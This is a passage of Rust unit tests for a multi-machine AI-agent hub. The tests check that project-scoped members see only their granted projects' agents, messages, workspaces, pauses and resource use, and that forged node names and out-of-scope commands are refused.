            result: Some(v1::command_response::Result::Ok(v1::CommandOk {
                result: Some(v1::command_ok::Result::GrantList(listed())),
            })),
        };
        assert!(!s.confine_answer("n1", &mut unknown, None));
        // The same machine's list on another machine's name shows nothing: the scopes are that machine's.
        let mut elsewhere = v1::CommandResponse {
            request_id: "c".into(),
            result: Some(v1::command_response::Result::Ok(v1::CommandOk {
                result: Some(v1::command_ok::Result::GrantList(listed())),
            })),
        };
        assert!(s.confine_answer("n2", &mut elsewhere, Some(&signers)));
        assert!(
            matches!(&elsewhere.result, Some(v1::command_response::Result::Ok(v1::CommandOk {
            result: Some(v1::command_ok::Result::GrantList(l)) })) if l.grants.is_empty())
        );
        // Ending: only an id the machine lists as one of theirs; a helper grant, a remote one, one the owner or another member signed,
        // or an unknown id is refused.
        for id in ["g-project", "g-agent", "g-old-device"] {
            assert!(s.may_revoke("n1", &listed(), id, &signers), "{id}");
        }
        for id in [
            "g-node",
            "g-other",
            "g-theirs",
            "g-owners",
            "g-colleague",
            "approval-1",
            "r-1",
            "missing",
            "",
        ] {
            assert!(!s.may_revoke("n1", &listed(), id, &signers), "{id}");
        }
        // An id listed twice (a grant and a remote grant of the same id) is never ended for a member: ending it ends both.
        let mut twice = listed();
        twice.remote_grants[0].grant_id = "g-agent".into();
        assert!(!s.may_revoke("n1", &twice, "g-agent", &signers));
        let mut helper_twin = listed();
        helper_twin.grants[5].grant_id = "g-project".into();
        assert!(!s.may_revoke("n1", &helper_twin, "g-project", &signers));
        // Nor an id that is also a start grant's.
        let mut start_twin = listed();
        if let Some(g) = start_twin.start_grants[0].grant.as_mut() {
            g.grant_id = "g-agent".into();
        }
        assert!(!s.may_revoke("n1", &start_twin, "g-agent", &signers));
        assert!(!s.may_revoke("n1", &listed(), "s-1", &signers));
    }

    #[test]
    fn a_member_is_replayed_the_config_and_commands_of_only_the_agents_they_may_see() {
        let mut full = View::default();
        let mut s = scope(&["n1/id:shared"]);
        let cmds = |node: &str, id: &str| {
            ev(
                node,
                Body::AgentCommands(v1::AgentCommands {
                    agent_id: id.into(),
                    commands: vec![v1::AgentCommand {
                        name: "review".into(),
                        ..Default::default()
                    }],
                }),
            )
        };
        for (event, visible) in [
            (agent("n1", "a1", "id:shared"), true),
            (agent("n2", "a2", "id:shared"), false),
            (cmds("n1", "a1"), true),
            (cmds("n2", "a2"), false),
        ] {
            full.apply(&event);
            assert_eq!(s.admit(&event), visible);
        }
        assert_eq!(full.session_replay().len(), 2);
        let replay = s.filter_view(&full).session_replay();
        assert_eq!(replay.len(), 1);
        assert_eq!(replay[0].producer_id, "n1");
    }

    /// ADR-0101: an agent's always answer reaches only the people who may see that agent.
    #[test]
    fn an_always_answer_is_seen_only_with_its_agent() {
        let mut s = scope(&["n1/id:shared"]);
        let always = |node: &str, id: &str| {
            ev(
                node,
                Body::AgentAlwaysAllowed(v1::AgentAlwaysAllowed {
                    agent_id: id.into(),
                    approval_id: "ap-1".into(),
                    action: "run_command".into(),
                    ..Default::default()
                }),
            )
        };
        for (event, visible) in [
            (agent("n1", "a1", "id:shared"), true),
            (agent("n1", "a2", "id:private"), false),
            (always("n1", "a1"), true),
            (always("n1", "a2"), false),
            (always("n1", "never-seen"), false),
        ] {
            assert_eq!(s.admit(&event), visible);
        }
    }

    /// ADR-0094: what runs inside a terminal reaches only the people who may see that agent.
    #[test]
    fn what_runs_inside_a_terminal_is_seen_only_with_its_agent() {
        let mut s = scope(&["n1/id:shared"]);
        let inside = |node: &str, id: &str| {
            ev(
                node,
                Body::AgentRunsInside(v1::AgentRunsInside {
                    agent_id: id.into(),
                    kind: "codex".into(),
                }),
            )
        };
        for (event, visible) in [
            (agent("n1", "a1", "id:shared"), true),
            (agent("n1", "a2", "id:private"), false),
            (inside("n1", "a1"), true),
            (inside("n1", "a2"), false),
            (inside("n1", "never-seen"), false),
        ] {
            assert_eq!(s.admit(&event), visible);
        }
    }

    #[test]
    fn a_guest_member_is_never_given_the_plan_limits_of_a_machine() {
        let mut full = View::default();
        let mut s = scope(&["n1/id:shared"]);
        let obs = ev(
            "n1",
            Body::AgentQuotaObserved(v1::AgentQuotaObserved {
                node_id: "n1".into(),
                tool: "codex".into(),
                window: "five_hour".into(),
                used_percent: 40,
                ..Default::default()
            }),
        );
        full.apply(&obs);
        full.apply(&agent("n1", "a1", "id:shared"));
        // The owner's view replays it; the guest, who may see a project on that very machine, neither live nor on connect.
        assert_eq!(full.session_replay().len(), 1);
        assert!(!s.admit(&obs));
        assert!(s.filter_view(&full).session_replay().is_empty());
    }

    /// ADR-0156 slice 1: a machine's plan on its owner's routes is not a project's until slice 2's project view.
    #[test]
    fn a_scoped_window_is_never_given_a_route_reading() {
        let mut s = scope(&["n1/id:shared"]);
        let obs = ev(
            "n1",
            Body::QuotaRouteObserved(v1::QuotaRouteObserved {
                route: "team-max".into(),
                kind: "claude-code".into(),
                window: "five_hour".into(),
                level: "low".into(),
                attribution: "run".into(),
                source: "statusline".into(),
                ..Default::default()
            }),
        );
        assert!(!s.admit(&obs));
    }

    #[test]
    fn portable_identity_does_not_grant_another_nodes_workspace_or_arbitrary_directory_launch() {
        let mut full = View::default();
        let mut s = scope(&["n1/id:shared"]);
        let workspace = |node: &str, id: &str| {
            ev(
                node,
                Body::WorkspaceRegistered(v1::WorkspaceRegistered {
                    workspace_id: id.into(),
                    node_id: "forged-node".into(),
                    project_id: "id:shared".into(),
                    path: "/private".into(),
                    ..Default::default()
                }),
            )
        };
        for (event, visible) in [
            (workspace("n1", "w1"), true),
            (workspace("n2", "w2"), false),
            (agent("n1", "a1", "id:shared"), true),
            (agent("n2", "a2", "id:shared"), false),
            (
                ev(
                    "n1",
                    Body::AgentWorkspaceBound(v1::AgentWorkspaceBound {
                        agent_id: "a1".into(),
                        workspace_id: "w1".into(),
                    }),
                ),
                true,
            ),
            (
                ev(
                    "n2",
                    Body::AgentWorkspaceBound(v1::AgentWorkspaceBound {
                        agent_id: "a2".into(),
                        workspace_id: "w2".into(),
                    }),
                ),
                false,
            ),
        ] {
            full.apply(&event);
            assert_eq!(s.admit(&event), visible);
        }
        let cut = s.filter_view(&full);
        assert_eq!(cut.workspaces.len(), 1);
        assert_eq!(cut.workspaces["n1/w1"].node_id, "n1");
        assert_eq!(cut.agent_workspaces.len(), 1);
        assert_eq!(
            Scope::from_view(["n1/id:shared".to_string()].into(), &full).filter_view(&full),
            cut
        );
        let query = |id: &str| {
            C::WorkspaceQuery(v1::WorkspaceQuery {
                workspace_id: id.into(),
                operation: "read".into(),
                ..Default::default()
            })
        };
        assert!(s.command_allowed("n1", &query("w1")));
        assert!(!s.command_allowed("n2", &query("w2")));
        assert!(!s.command_allowed("n1", &C::DirectoryInspect(v1::DirectoryInspect::default())));
        assert!(!s.command_allowed(
            "n1",
            &C::AgentLaunch(v1::AgentLaunch {
                project_id: "id:shared".into(),
                ..Default::default()
            })
        ));
        assert!(!s.admit(&ev(
            "n2",
            Body::WorkspaceStatusChanged(v1::WorkspaceStatusChanged {
                workspace_id: "w2".into(),
                ..Default::default()
            })
        )));
    }

    #[test]
    fn a_node_cannot_place_its_agent_or_checkout_on_another_machine_by_naming_it() {
        // `n2` says `node_id: "n1"`: what it reports is still `n2`'s, so a member of `n1/mine` neither sees nor commands it.
        let forged = [
            ev(
                "n2",
                Body::AgentStarted(v1::AgentStarted {
                    agent_id: "a".into(),
                    node_id: "n1".into(),
                    project_id: "mine".into(),
                    ..Default::default()
                }),
            ),
            ev(
                "n2",
                Body::CheckoutDiscovered(v1::CheckoutDiscovered {
                    checkout_id: "c".into(),
                    node_id: "n1".into(),
                    project_id: "mine".into(),
                    path: "/p".into(),
                }),
            ),
        ];
        let mut full = View::default();
        let mut s = scope(&["n1/mine"]);
        for e in &forged {
            full.apply(e);
            assert!(!s.admit(e));
        }
        let rebuilt = Scope::from_view(["n1/mine".to_string()].into(), &full);
        for sc in [&s, &rebuilt] {
            assert!(!sc.command_allowed(
                "n2",
                &C::AgentPrompt(v1::AgentPrompt {
                    attachment_ids: Vec::new(),
                    agent_id: "a".into(),
                    ..Default::default()
                })
            ));
            assert!(!sc.command_allowed(
                "n2",
                &C::WorktreeCreate(v1::WorktreeCreate {
                    checkout_id: "c".into(),
                    ..Default::default()
                })
            ));
        }
        let cut = rebuilt.filter_view(&full);
        assert!(cut.agents.is_empty() && cut.checkouts.is_empty());
        assert_eq!(s.filter_view(&full), cut);
    }

    /// #905: a message between machines is recorded by both nodes. The sender's copy is the member's when the sender is theirs; the
    /// receiver's copy names the sender `<origin>/<agent>` in its producer's words, which no node may say for another node, so it
    /// grants nothing (the window folds the two copies into one row for whoever sees both).
    #[test]
    fn a_message_between_machines_is_the_members_by_the_senders_own_copy_only() {
        let mut s = scope(&["n1/mine"]);
        for e in [
            checkout("n1", "c1", "mine"),
            agent("n1", "a1", "mine"),
            checkout("n2", "c2", "theirs"),
            agent("n2", "b1", "theirs"),
        ] {
            s.admit(&e);
        }
        let posted = |node: &str, from: &str, to: &str| {
            ev(
                node,
                Body::MessagePosted(v1::MessagePosted {
                    message_id: "m-1".into(),
                    from_agent_id: from.into(),
                    to: to.into(),
                    body: "ping".into(),
                }),
            )
        };
        assert!(s.admit(&posted("n1", "a1", "n2/b1")), "the sender's copy");
        assert!(
            !s.admit(&posted("n2", "n1/a1", "b1")),
            "the receiver's copy is not admitted by the name it gives the sender"
        );
        // A member of the receiving project does not see what another project's agent said.
        let mut r = scope(&["n2/theirs"]);
        for e in [
            agent("n1", "a1", "mine"),
            checkout("n2", "c2", "theirs"),
            agent("n2", "b1", "theirs"),
        ] {
            r.admit(&e);
        }
        assert!(!r.admit(&posted("n1", "a1", "n2/b1")));
        assert!(!r.admit(&posted("n2", "n1/a1", "b1")));
    }

    /// t-19136 (DECISION PENDING, the maintainer's): on one machine, a member of p is told what p's agent writes to q's agent, and
    /// `to` still names q's agent (the window shows it as its bare id); what q's agent writes to p's agent is not told. ADR-0103 places a
    /// message by its sender; whether a scoped window should get "another project" in place of the name is open. Change this test only
    /// with that decision. A channel post is not part of the question: a channel is the sender's own project's.
    #[test]
    fn a_members_window_is_told_the_other_projects_recipient_decision_pending() {
        let mut s = scope(&["n1/mine"]);
        for e in [agent("n1", "a1", "mine"), agent("n1", "b1", "theirs")] {
            s.admit(&e);
        }
        let posted = |from: &str, to: &str| {
            ev(
                "n1",
                Body::MessagePosted(v1::MessagePosted {
                    message_id: "m-1".into(),
                    from_agent_id: from.into(),
                    to: to.into(),
                    body: "ping".into(),
                }),
            )
        };
        let to_theirs = posted("a1", "b1");
        assert!(s.admit(&to_theirs), "p's agent's own words are p's");
        // What the window is sent is made one step later (server/client.rs): `None` there means the event goes as it is.
        let sent = s.redact_helper_parent(&to_theirs).unwrap_or(to_theirs);
        assert!(
            matches!(&sent.body, Some(Body::MessagePosted(m)) if m.to == "b1"),
            "the recipient's name is passed on as it is (pending)"
        );
        assert!(
            !s.admit(&posted("b1", "a1")),
            "what q's agent writes to p's agent is never told"
        );
        assert!(
            s.admit(&posted("a1", "#project")),
            "a channel reaches the sender's own project only (broker.rs), so it is p's room"
        );
    }

    /// ADR-0103: the hub's board writes mesh events with hub-wide agent keys. A member who owns both ends sees the hub's copy just
    /// as they see the node's copy with local ids; an end outside the grant is still hidden.
    #[test]
    fn a_hub_handoff_and_message_are_the_members_when_both_agents_are() {
        let mut s = scope(&["n1/mine"]);
        for e in [
            agent("n1", "a1", "mine"),
            agent("n1", "a2", "mine"),
            agent("n2", "b1", "theirs"),
        ] {
            s.admit(&e);
        }
        let handoff = |node: &str, from: &str, to: &str| {
            ev(
                node,
                Body::HandoffCreated(v1::HandoffCreated {
                    task_id: "t-1".into(),
                    from_agent_id: from.into(),
                    to_agent_id: to.into(),
                    summary: "done".into(),
                    refs: Vec::new(),
                }),
            )
        };
        let message = |node: &str, from: &str, to: &str| {
            ev(
                node,
                Body::MessagePosted(v1::MessagePosted {
                    message_id: "m-1".into(),
                    from_agent_id: from.into(),
                    to: to.into(),
                    body: "ping".into(),
                }),
            )
        };
        // The node's copies use local ids; the hub's copies use hub-wide keys.
        assert!(s.admit(&handoff("n1", "a1", "a2")));
        assert!(s.admit(&message("n1", "a1", "a2")));
        assert!(
            s.admit(&handoff("hub", "n1/a1", "n1/a2")),
            "the hub's handoff is hidden from the sender's member"
        );
        assert!(
            s.admit(&message("hub", "n1/a1", "n1/a2")),
            "the hub's message is hidden from the sender's member"
        );
        assert!(!s.admit(&handoff("hub", "n1/a1", "n2/b1")));
        assert!(!s.admit(&message("hub", "n2/b1", "n1/a1")));
    }

    /// ADR-0103 decision 3: a member's snapshot holds exactly the messages the live stream gave them (`admit`), and the owner's every
    /// copy. Run one sequence both ways, for members of either project, and compare.
    #[test]
    fn a_members_recent_messages_are_the_ones_they_would_have_got_live() {
        let posted = |node: &str, from: &str, to: &str, body: &str| {
            ev(
                node,
                Body::MessagePosted(v1::MessagePosted {
                    message_id: "m-1".into(),
                    from_agent_id: from.into(),
                    to: to.into(),
                    body: body.into(),
                }),
            )
        };
        let events = [
            checkout("n1", "c1", "mine"),
            agent("n1", "a1", "mine"),
            agent("n1", "a2", "mine"),
            agent("n1", "x1", "other"),
            checkout("n2", "c2", "theirs"),
            agent("n2", "b1", "theirs"),
            // Within a granted project.
            posted("n1", "a1", "a2", "next door"),
            // Between machines: the sender's copy and the receiver's.
            posted("n1", "a1", "n2/b1", "to theirs"),
            posted("n2", "n1/a1", "b1", "to theirs"),
            posted("n2", "b1", "n1/a1", "to mine"),
            posted("n1", "n2/b1", "a1", "to mine"),
            // A channel message: the sender's local copy, and a copy the hub delivered to the other machine.
            posted("n1", "a1", "#dev", "hello all"),
            posted("n2", "n1/a1", "b1", "[#dev] hello all"),
            // Another project on the same machine, and a sender nobody knows.
            posted("n1", "x1", "a1", "from other"),
            posted("n3", "z", "a1", "stranger"),
        ];
        let mut full = View::default();
        let mut live: BTreeMap<&str, (Scope, Vec<String>)> = ["n1/mine", "n2/theirs", "n1/other"]
            .into_iter()
            .map(|p| (p, (scope(&[p]), Vec::new())))
            .collect();
        for (i, e) in events.iter().enumerate() {
            full.apply_at(i as u64 + 1, e);
            for (s, got) in live.values_mut() {
                if s.admit(e) {
                    if let Some(Body::MessagePosted(m)) = &e.body {
                        got.push(m.body.clone());
                    }
                }
            }
        }
        let bodies = |v: &View| -> Vec<String> {
            crate::server::snapshot_of(v, events.len() as u64)
                .recent_messages
                .into_iter()
                .filter_map(|p| match p.event?.body? {
                    Body::MessagePosted(m) => Some(m.body),
                    _ => None,
                })
                .collect()
        };
        for (project, (_, got_live)) in &live {
            let cut = Scope::from_view([project.to_string()].into(), &full).filter_view(&full);
            assert_eq!(&bodies(&cut), got_live, "{project}");
        }
        assert_eq!(
            live["n1/mine"].1,
            ["next door", "to theirs", "hello all"],
            "the sender's own copies in the granted project"
        );
        assert_eq!(live["n2/theirs"].1, ["to mine"]);
        assert_eq!(live["n1/other"].1, ["from other"]);
        // The owner is sent every copy, the receivers' and the stranger's too.
        assert_eq!(bodies(&full).len(), 9);
    }

    /// ADR-0147 Amendment A point 4: an agent's unread count reaches a window exactly where its state does: the granted project's agent,
    /// never another's.
    #[test]
    fn an_agents_unread_count_is_scoped_like_its_state() {
        let mut s = scope(&["n1/mine"]);
        for e in [agent("n1", "a1", "mine"), agent("n1", "a2", "theirs")] {
            s.admit(&e);
        }
        for id in ["a1", "a2", "a3"] {
            let unread = ev(
                "n1",
                Body::AgentUnreadChanged(v1::AgentUnreadChanged {
                    agent_id: id.into(),
                    count: 2,
                    oldest_at_ms: 900,
                    ..Default::default()
                }),
            );
            let state = ev(
                "n1",
                Body::AgentStateChanged(v1::AgentStateChanged {
                    agent_id: id.into(),
                    state: 0,
                    reported: false,
                }),
            );
            assert_eq!(s.admit(&unread), s.admit(&state), "{id}");
            assert_eq!(s.admit(&unread), id == "a1", "{id}");
        }
    }

    /// ADR-0197 step 3 (t-11275, agent-249's ask): what an agent uses reaches a window exactly where its state does: a person granted
    /// only another project gets none of it, and no agent the hub does not know.
    #[test]
    fn an_agents_resources_reach_only_a_window_that_sees_the_agent() {
        let mut s = scope(&["n1/mine"]);
        for e in [agent("n1", "a1", "mine"), agent("n1", "a2", "theirs")] {
            s.admit(&e);
        }
        for id in ["a1", "a2", "a3"] {
            let used = ev(
                "n1",
                Body::AgentResources(v1::AgentResources {
                    agent_id: id.into(),
                    cpu_permille: 250,
                    memory_bytes: 1 << 30,
                    ..Default::default()
                }),
            );
            let state = ev(
                "n1",
                Body::AgentStateChanged(v1::AgentStateChanged {
                    agent_id: id.into(),
                    state: 0,
                    reported: false,
                }),
            );
            assert_eq!(s.admit(&used), s.admit(&state), "{id}");
            assert_eq!(s.admit(&used), id == "a1", "{id}");
        }
        // A person granted only another project sees none of the first's agents' use.
        let mut other = scope(&["n1/elsewhere"]);
        other.admit(&agent("n1", "a1", "mine"));
        let used = ev(
            "n1",
            Body::AgentResources(v1::AgentResources {
                agent_id: "a1".into(),
                ..Default::default()
            }),
        );
        assert!(!other.admit(&used));
    }

    /// t-12005: what a running job uses reaches a window exactly where its agent does, as it is told and in the view a window starts with.
    #[test]
    fn a_running_jobs_use_reaches_only_a_window_that_sees_its_agent() {
        let job = |id: u8, agent: &str| {
            ev(
                "n1",
                Body::JobChanged(v1::JobChanged {
                    job_id: vec![id; 16],
                    agent_id: agent.into(),
                    job_class: v1::JobClass::Test as i32,
                    state: v1::JobState::Running as i32,
                    ..Default::default()
                }),
            )
        };
        let used = |id: u8, agent: &str| {
            ev(
                "n1",
                Body::JobResources(v1::JobResources {
                    job_id: vec![id; 16],
                    agent_id: agent.into(),
                    memory_bytes: 1 << 30,
                    ..Default::default()
                }),
            )
        };
        let mut s = scope(&["n1/mine"]);
        let mut view = View::default();
        for e in [
            ev(
                "n1",
                Body::NodeOnline(v1::NodeOnline {
                    node_id: "n1".into(),
                    ..Default::default()
                }),
            ),
            agent("n1", "a1", "mine"),
            agent("n1", "a2", "theirs"),
            job(1, "a1"),
            job(2, "a2"),
            used(1, "a1"),
            used(2, "a2"),
        ] {
            view.apply(&e);
            s.admit(&e);
        }
        for (id, agent) in [(1, "a1"), (2, "a2"), (3, "a3")] {
            assert_eq!(s.admit(&used(id, agent)), agent == "a1", "{agent}");
        }
        assert_eq!(view.nodes["n1"].jobs.len(), 2);
        assert!(view.nodes["n1"].jobs.iter().all(|j| j.resources.is_some()));
        let cut = s.filter_view(&view);
        let seen: Vec<&str> = cut.nodes["n1"]
            .jobs
            .iter()
            .map(|j| j.agent_id.as_str())
            .collect();
        assert_eq!(seen, ["a1"]);
    }

    #[test]
    fn a_member_sees_what_belongs_to_a_granted_project_and_nothing_of_another() {
        let mut s = scope(&["n1/mine"]);
        let seen: Vec<bool> = [
            checkout("n1", "c1", "mine"),
            checkout("n1", "c2", "theirs"),
            agent("n1", "a1", "mine"),
            agent("n1", "a2", "theirs"),
            ev(
                "n1",
                Body::AgentStateChanged(v1::AgentStateChanged {
                    agent_id: "a1".into(),
                    state: 0,
                    reported: false,
                }),
            ),
            ev(
                "n1",
                Body::AgentStateChanged(v1::AgentStateChanged {
                    agent_id: "a2".into(),
                    state: 0,
                    reported: false,
                }),
            ),
            ev(
                "n1",
                Body::TerminalOpened(v1::TerminalOpened {
                    terminal_id: "t1".into(),
                    node_id: "n1".into(),
                    purpose: 0,
                    agent_id: "a1".into(),
                }),
            ),
            ev(
                "n1",
                Body::TerminalOpened(v1::TerminalOpened {
                    terminal_id: "t2".into(),
                    node_id: "n1".into(),
                    purpose: 0,
                    agent_id: "a2".into(),
                }),
            ),
            // A terminal that belongs to no agent is nobody's but the owner's.
            ev(
                "n1",
                Body::TerminalOpened(v1::TerminalOpened {
                    terminal_id: "t3".into(),
                    node_id: "n1".into(),
                    purpose: 0,
                    agent_id: String::new(),
                }),
            ),
            ev(
                "n1",
                Body::ApprovalRequested(v1::ApprovalRequested {
                    approval_id: "p1".into(),
                    agent_id: "a2".into(),
                    action: "x".into(),
                    detail: "secret".into(),
                    expires_at_ms: 0,
                    ..Default::default()
                }),
            ),
            ev(
                "n1",
                Body::MessagePosted(v1::MessagePosted {
                    message_id: "m".into(),
                    from_agent_id: "a2".into(),
                    to: "a1".into(),
                    body: "b".into(),
                }),
            ),
            // Another machine that hosts none of their projects does not even show up.
            ev(
                "n2",
                Body::NodeOnline(v1::NodeOnline {
                    missing_projects: Vec::new(),
                    root_step_build: String::new(),
                    root_step_command: String::new(),
                    agent_namespaces: String::new(),
                    agent_namespaces_fix: String::new(),
                    release_target: String::new(),
                    update_channel: String::new(),
                    update_auto: String::new(),
                    update_auto_off: String::new(),
                    process_run_id: String::new(),
                    node_id: "n2".into(),
                    hostname: "h".into(),
                    os: "o".into(),
                    build: "b".into(),
                    binary: String::new(),
                    retained_agent_runs: Vec::new(),
                    confinement_sockets: String::new(),
                    confinement_offline: String::new(),
                }),
            ),
            ev(
                "n1",
                Body::NodeOnline(v1::NodeOnline {
                    missing_projects: Vec::new(),
                    root_step_build: String::new(),
                    root_step_command: String::new(),
                    agent_namespaces: String::new(),
                    agent_namespaces_fix: String::new(),
                    release_target: String::new(),
                    update_channel: String::new(),
                    update_auto: String::new(),
                    update_auto_off: String::new(),
                    process_run_id: String::new(),
                    node_id: "n1".into(),
                    hostname: "h".into(),
                    os: "o".into(),
                    build: "b".into(),
                    binary: String::new(),
                    retained_agent_runs: Vec::new(),
                    confinement_sockets: String::new(),
                    confinement_offline: String::new(),
                }),
            ),
        ]
        .iter()
        .map(|e| s.admit(e))
        .collect();
        assert_eq!(
            seen,
            [
                true, false, true, false, true, false, true, false, false, false, false, false,
                true
            ]
        );
        // What a hidden thing closes stays hidden, and what is theirs is closed visibly.
        assert!(!s.admit(&ev(
            "n1",
            Body::TerminalClosed(v1::TerminalClosed {
                terminal_id: "t2".into()
            })
        )));
        assert!(s.admit(&ev(
            "n1",
            Body::TerminalClosed(v1::TerminalClosed {
                terminal_id: "t1".into()
            })
        )));
    }

    /// ADR-0210: a person limited to projects pauses and resumes those on machines that have them, and of any pause sees the rows of the
    /// agents they see, in the snapshot, the events and the answers alike.
    #[test]
    fn a_pause_is_cut_to_the_agents_a_person_sees_and_only_their_projects_are_paused() {
        let mut full = View::default();
        let mut s = scope(&["n1/mine"]);
        let online = Body::NodeOnline(v1::NodeOnline {
            node_id: "n1".into(),
            ..Default::default()
        });
        for e in [
            ev("n1", online),
            agent("n1", "a1", "mine"),
            agent("n1", "a2", "theirs"),
            agent("n2", "a1", "mine"),
        ] {
            full.apply(&e);
            s.admit(&e);
        }
        let pause = |id: &str, project: &str, agents: &[&str]| v1::AgentsPauseChanged {
            pause_id: id.into(),
            project_id: project.into(),
            phase: v1::AgentsPausePhase::Waiting as i32,
            person_id: "eda".into(),
            person_name: "Eda".into(),
            rows: agents
                .iter()
                .map(|a| v1::AgentsPauseRow {
                    agent_id: (*a).into(),
                    state: v1::AgentsPauseRowState::WrappingUp as i32,
                    code: String::new(),
                })
                .collect(),
            ..Default::default()
        };
        // The pause as it is, and the project and the agents this person is shown; none: nothing of it.
        type Shown = Option<(&'static str, &'static [&'static str])>;
        let cases: [(v1::AgentsPauseChanged, Shown); 5] = [
            (pause("p-1", "", &["a1", "a2"]), Some(("", &["a1"]))),
            (pause("p-2", "mine", &["a1"]), Some(("mine", &["a1"]))),
            // Their agent helps one of another project.
            (pause("p-3", "theirs", &["a1", "a2"]), Some(("", &["a1"]))),
            (pause("p-4", "theirs", &["a2"]), None),
            // Nobody is seen yet; that it is theirs to change is known.
            (pause("p-5", "mine", &[]), Some(("mine", &[]))),
        ];
        let want = |p: &v1::AgentsPauseChanged, shown: Shown| {
            shown.map(|(project, agents)| v1::AgentsPauseChanged {
                person_id: String::new(),
                person_name: String::new(),
                ..pause(&p.pause_id, project, agents)
            })
        };
        let answer = |result| v1::CommandResponse {
            result: Some(v1::command_response::Result::Ok(v1::CommandOk {
                result: Some(result),
            })),
            ..Default::default()
        };
        use v1::command_ok::Result as Ok_;
        for (p, shown) in &cases {
            let e = ev("n1", Body::AgentsPauseChanged(p.clone()));
            full.apply(&e);
            assert_eq!(s.admit(&e), shown.is_some(), "{}", p.pause_id);
            if let Some(shown) = want(p, *shown) {
                let cut = s.cut_pause_event(&e).and_then(|e| e.body);
                assert_eq!(cut, Some(Body::AgentsPauseChanged(shown)));
            }
            let mut r = answer(Ok_::AgentsPause(p.clone()));
            assert_eq!(s.confine_answer("n1", &mut r, None), shown.is_some());
            if let Some(shown) = want(p, *shown) {
                assert_eq!(r, answer(Ok_::AgentsPause(shown)));
            }
        }
        let rebuilt = Scope::from_view(["n1/mine".to_string()].into(), &full);
        for s in [&s, &rebuilt] {
            let seen = s.filter_view(&full).nodes["n1"].pauses.clone();
            let all: Vec<_> = cases.iter().filter_map(|(p, x)| want(p, *x)).collect();
            assert_eq!(seen, all);
            let allowed = |node: &str, project: &str| {
                let (project_id, pause_id) = (project.to_string(), "p".to_string());
                let look = v1::AgentsPausePreview {
                    project_id: project_id.clone(),
                };
                let resume = v1::AgentsResume {
                    pause_id,
                    project_id: project_id.clone(),
                    authorization: None,
                };
                let pause = v1::AgentsPause {
                    project_id,
                    ..Default::default()
                };
                let setting = Command::AgentsPause(v1::AgentsPause {
                    save_setting: true,
                    ..pause.clone()
                });
                assert!(!s.command_allowed(node, &setting), "the machine's");
                let all = [
                    Command::AgentsPausePreview(look),
                    Command::AgentsPause(pause),
                    Command::AgentsResume(resume),
                ];
                assert!(all.iter().all(Scope::answers_confined));
                all.map(|c| s.command_allowed(node, &c))
            };
            assert_eq!(allowed("n1", "mine"), [true; 3]);
            for (node, project) in [("n1", ""), ("n1", "theirs"), ("n2", "mine"), ("n1", "x")] {
                assert_eq!(allowed(node, project), [false; 3], "{node} {project}");
            }
            let change = |node: &str, id: &str| {
                let change = v1::AgentsPauseChange {
                    pause_id: id.into(),
                    ..Default::default()
                };
                s.command_allowed(node, &Command::AgentsPauseChange(change))
            };
            let may = ["p-1", "p-2", "p-3", "p-4", "p-5", "p-6"].map(|id| change("n1", id));
            assert_eq!(may, [false, true, false, false, true, false]);
            assert!(!change("n2", "p-2"));
        }
        let row = |agent: &str| v1::AgentsPausePreviewRow {
            agent_id: agent.into(),
            helpers_elsewhere: vec!["n2/a1".into(), "n1/a1".into()],
            ..Default::default()
        };
        let mut r = answer(Ok_::AgentsPausePreview(v1::AgentsPausePreviewResult {
            rows: vec![row("a1"), row("a2")],
            ..Default::default()
        }));
        assert!(s.confine_answer("n1", &mut r, None));
        let mut left = row("a1");
        left.helpers_elsewhere.remove(0);
        let want = v1::AgentsPausePreviewResult {
            rows: vec![left],
            ..Default::default()
        };
        assert_eq!(r, answer(Ok_::AgentsPausePreview(want)));
    }

    /// ADR-0210: a window that was sent a pause for the sake of a row hears its end without one, and what is over, or was said before the
    /// machine's new start, can no longer be addressed.
    #[test]
    fn a_window_hears_the_end_of_a_pause_it_was_shown_and_an_old_pause_is_forgotten() {
        use v1::AgentsPausePhase as Phase;
        let said = |id: &str, project: &str, phase: Phase, agent: Option<&str>| {
            let row = |a: &str| v1::AgentsPauseRow {
                agent_id: a.into(),
                state: v1::AgentsPauseRowState::Paused as i32,
                code: String::new(),
            };
            let pause = v1::AgentsPauseChanged {
                pause_id: id.into(),
                project_id: project.into(),
                phase: phase as i32,
                person_id: "eda".into(),
                rows: agent.into_iter().map(row).collect(),
                ..Default::default()
            };
            ev("n1", Body::AgentsPauseChanged(pause))
        };
        let online = |node: &str| {
            let start = v1::NodeOnline {
                node_id: node.into(),
                ..Default::default()
            };
            ev(node, Body::NodeOnline(start))
        };
        let change = |s: &Scope| {
            let change = v1::AgentsPauseChange {
                pause_id: "p-2".into(),
                ..Default::default()
            };
            s.command_allowed("n1", &Command::AgentsPauseChange(change))
        };
        let mut full = View::default();
        let mut live = scope(&["n1/mine"]);
        for e in [
            online("n1"),
            agent("n1", "a1", "mine"),
            agent("n1", "a2", "theirs"),
            said("p-1", "", Phase::Paused, Some("a1")),
            said("p-2", "mine", Phase::Paused, None),
            said("p-3", "", Phase::Paused, Some("a2")),
        ] {
            full.apply(&e);
            live.admit(&e);
        }
        let rebuilt = Scope::from_view(["n1/mine".to_string()].into(), &full);
        for mut s in [live, rebuilt] {
            assert!(change(&s));
            for phase in [Phase::Paused, Phase::Done] {
                let e = said("p-1", "", phase, None);
                assert!(s.admit(&e), "{phase:?}");
                let Some(Body::AgentsPauseChanged(p)) = s.cut_pause_event(&e).unwrap().body else {
                    panic!("a pause")
                };
                assert_eq!((p.phase(), p.person_id.as_str()), (phase, ""));
                assert!(!s.admit(&said("p-3", "", phase, None)), "never shown");
            }
            assert!(!s.admit(&said("p-1", "", Phase::Done, None)), "told once");
            let mut again = s.clone();
            again.admit(&online("n2"));
            assert!(change(&again), "another machine's start");
            again.admit(&online("n1"));
            assert!(!change(&again) && again.shown_pauses.is_empty());
            assert!(s.admit(&said("p-2", "mine", Phase::Cancelled, None)));
            assert!(!change(&s) && s.pauses.is_empty() && s.shown_pauses.is_empty());
        }
    }

    #[test]
    fn the_snapshot_is_cut_to_the_granted_projects_and_commands_follow_the_same_line() {
        let mut full = View::default();
        let mut s = scope(&["n1/mine"]);
        for e in [
            checkout("n1", "c1", "mine"),
            checkout("n1", "c2", "theirs"),
            agent("n1", "a1", "mine"),
            agent("n1", "a2", "theirs"),
            ev(
                "n1",
                Body::NodeOnline(v1::NodeOnline {
                    missing_projects: Vec::new(),
                    root_step_build: String::new(),
                    root_step_command: String::new(),
                    agent_namespaces: String::new(),
                    agent_namespaces_fix: String::new(),
                    release_target: String::new(),
                    update_channel: String::new(),
                    update_auto: String::new(),
                    update_auto_off: String::new(),
                    process_run_id: String::new(),
